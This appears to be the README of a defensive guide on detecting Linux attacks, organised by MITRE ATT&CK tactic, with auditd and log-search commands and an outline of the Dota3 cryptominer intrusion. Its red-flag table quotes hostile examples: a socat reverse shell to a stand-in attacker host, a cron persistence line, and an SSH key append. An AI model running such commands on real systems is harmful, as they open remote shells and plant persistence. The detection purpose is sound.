# Linux Threat Detection

> **Comprehensive guide to detecting Linux threats - from Initial Access to Impact**

Advanced practical resource for SOC analysts, incident responders, and Linux security professionals to understand, detect, and respond to sophisticated Linux-based attacks using MITRE ATT&CK framework.

## 📋 Complete Coverage

| Phase | Techniques | Indicators |
|-------|-----------|-----------|
| **Initial Access** | SSH brute force, exploits, supply chain | Failed/successful SSH, web error patterns |
| **Execution** | Command injection, reverse shells | Process creation from web service |
| **Persistence** | Cron, systemd, SSH keys, accounts | File changes in /etc/systemd, authorized_keys |
| **Privilege Escalation** | Kernel exploit, SUID, sudo | UID change in auditd logs |
| **Discovery** | whoami, id, systeminfo, network scan | Spike of discovery commands |
| **Lateral Movement** | Exploitation, credentials, tools | SSH scanning, internal network probes |
| **Command & Control** | Tool transfer, C2 connections | wget/curl downloads, reverse shells |
| **Exfiltration** | Archive creation, SCP transfer | tar/zip, scp commands, large transfers |
| **Impact** | Cryptominer, ransomware, botnet | High CPU, file encryption, DDoS traffic |

## 🚀 Quick Navigation

* **[Initial Access](/Initial-Access.md)** - SSH, exposed services, supply chain attacks
* **[Execution](/Execution.md)** - Command injection, reverse shells
* **[Persistence](/Persistence.md)** - Cron, systemd, SSH keys, user accounts
* **[Privilege Escalation](/Privilege-Escalation.md)** - Exploit detection via UID changes
* **[Discovery](/Discovery.md)** - Post-breach enumeration detection
* **[Lateral Movement](/Lateral-Movement.md)** - Internal network exploitation
* **[Command Control](/Command-Control.md)** - Malware delivery detection
* **[Exfiltration](/Exfiltration.md)** - Data theft indicators
* **[Impact](/Impact.md)** - Cryptominer, ransomware, botnets
* **[Process Tree Analysis](/Process-Tree-Analysis.md)** - Building attack chains
* **[Dota3 Case Study](/Dota3-Case-Study.md)** - Real malware analysis walkthrough
* **[Detection Techniques](/Detection-Techniques.md)** - Tools and methods
* **[Best Practices](/Best-Practices.md)** - SOC workflows
* **[Troubleshooting](/Troubleshooting.md)** - Common issues

## 📊 Real-World Attack Example: Dota3 Cryptominer

```
Initial Access (SSH Brute Force)
  ↓ [Detection: Multiple failed logins → 1 success]
  
Discovery (whoami, id, lscpu)
  ↓ [Detection: Spike of discovery commands]
  
Persistence (SSH key replacement)
  ↓ [Detection: authorized_keys modification + "mdrfckr" marker]
  
Malware Download (dota3.tar.gz via SCP)
  ↓ [Detection: File creation in /tmp/.X26-unix]
  
Execution (nohup /tmp/.X26-unix/.rsync/initall)
  ↓ [Detection: XMRig cryptominer process + mining pool connection]
  
Network Scanning (tsm binary scanning 192.168 and 172.16)
  ↓ [Detection: Port 22 scanning activity]
  
RESULT: Complete system compromise with persistent cryptominer
```

## 🎯 Key Detection Methods

### 1. Auditd Process Trees
```bash
ausearch -i -x whoami              # Find suspicious command
ausearch -i --pid [PID]            # Trace parent
ausearch -i --ppid [PPID]          # Find all children
```

### 2. Authentication Logs
```bash
grep "Accepted password" /var/log/auth.log    # Successful SSH
grep "Failed" /var/log/auth.log               # Failed attempts
```

### 3. File Monitoring
```bash
ausearch -i -f /etc/systemd/system            # Service creation
ausearch -i -f /.ssh/authorized_keys         # SSH key changes
ausearch -i -f /etc/cron.d                   # Cron persistence
```

### 4. Web Logs
```bash
grep ";whoami" /var/log/nginx/access.log     # Command injection
grep " 200 " /var/log/nginx/access.log       # Successful exploit
```

## 🔴 Critical Red Flags

| Indicator | Severity | Example |
|-----------|----------|---------|
| whoami from web service | CRITICAL | /opt/app.py spawns whoami |
| Multiple failed SSH + success | CRITICAL | 100x failures then 1 success |
| Discovery command chain | HIGH | whoami→id→uname→systeminfo |
| /tmp/.hidden binary execution | HIGH | /tmp/.X26-unix/initall |
| SSH key modification | HIGH | echo "KEY" >> authorized_keys |
| Cron job creation | HIGH | @reboot nohup /malware & |
| Reverse shell (socat, nc) | CRITICAL | socat TCP:attacker:PORT EXEC:bash |
| Cryptominer indicators | HIGH | xmrig process + mining pool |

## 📚 Learning Path

**Level 1 - Basics**
1. Understand [Initial Access](/Initial-Access.md) methods
2. Learn SSH attack indicators
3. Check [Quick Reference](/Quick-Reference.md)

**Level 2 - Intermediate**
1. Study complete [Dota3 Case Study](/Dota3-Case-Study.md)
2. Master [Process Tree Analysis](/Process-Tree-Analysis.md)
3. Learn all 9 MITRE tactics

**Level 3 - Advanced**
1. Build detection rules per tactic
2. Implement SIEM correlation
3. Analyze complex attack chains

## 🛠️ Tools Used

- **auditd** - Process and file monitoring
- **ausearch** - Auditd query tool
- **/var/log/auth.log** - Authentication events
- **/var/log/nginx/access.log** - Web server logs
- **grep/awk** - Log filtering
- **SIEM** - Splunk, ELK Stack

## ✨ Key Features

✅ 100+ real attack commands and indicators  
✅ Complete MITRE ATT&CK coverage (9 tactics)  
✅ Real-world malware analysis (Dota3)  
✅ Process tree building techniques  
✅ Production-ready detection patterns  
✅ Multi-source correlation  
✅ SOC investigation workflows  

## 🔒 Security Notice

This guide is for **authorized security testing only**.

- Use only on systems you own or have authorization
- Follow all applicable laws
- Document investigations properly
- Follow responsible disclosure

## 📖 Additional Resources

* [MITRE ATT&CK Linux](https://attack.mitre.org/matrices/enterprise/linux/)
* [Auditd Documentation](https://access.redhat.com/documentation/en-us/red_hat_enterprise_linux/7/html/security_guide/chap-system_auditing)
* [CrowdStrike Threat Reports](https://www.crowdstrike.com/research/)
* [Mandiant Intelligence](https://www.mandiant.com/)

## ⚖️ License

MIT License - See [LICENSE](/LICENSE)

---

**Start with:** [Initial Access](/Initial-Access.md) or [Quick Reference](/Quick-Reference.md)

**Study Real Attack:** [Dota3 Case Study](/Dota3-Case-Study.md)

**Master Technique:** [Process Tree Analysis](/Process-Tree-Analysis.md)
